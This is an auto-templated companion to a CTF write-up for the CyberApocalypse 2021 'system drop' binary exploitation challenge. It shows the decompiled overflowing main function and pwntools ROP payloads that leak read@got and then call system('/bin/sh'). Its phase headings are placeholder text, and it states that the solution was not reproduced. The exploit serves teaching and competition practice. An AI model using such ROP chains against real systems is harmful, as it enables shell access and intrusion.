# system drop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FDCD0AC0CA8437C2`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/system_drop/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/system_drop/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for system drop.

## Concept

This one had a very obvious vulnerability i.e. stack overflow:- The protection was just the NX Enabled, PIE was disabled as well.

## Objective

Reproduce the documented solution for system drop and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char buf[32]; // [rsp+0h] [rbp-20h] BYREF

  alarm(0xFu);
  read(0, buf, 0x100uLL);
  return 1;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```py
pop_rdi = 0x00000000004005d3
syscall = 0x000000000040053b
pop_rsi = 0x00000000004005d1

payload = b"A"*40
payload += p64(pop_rsi)
payload += p64(elf.got['read'])
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(1)
payload += p64(syscall)
payload += p64(elf.symbols['main'])
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
pop_rsi = read@got
r15 = 0x0
rdi = 1
syscall - > write(1, rea@got, rdx=100) rdx value was already 1
main -> jump to main

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
payload = b"A"*40
payload += p64(0x0000000000400416)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(0x0000000000400416)
payload += p64(libc.symbols['system'])
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/system_drop/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/system_drop/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
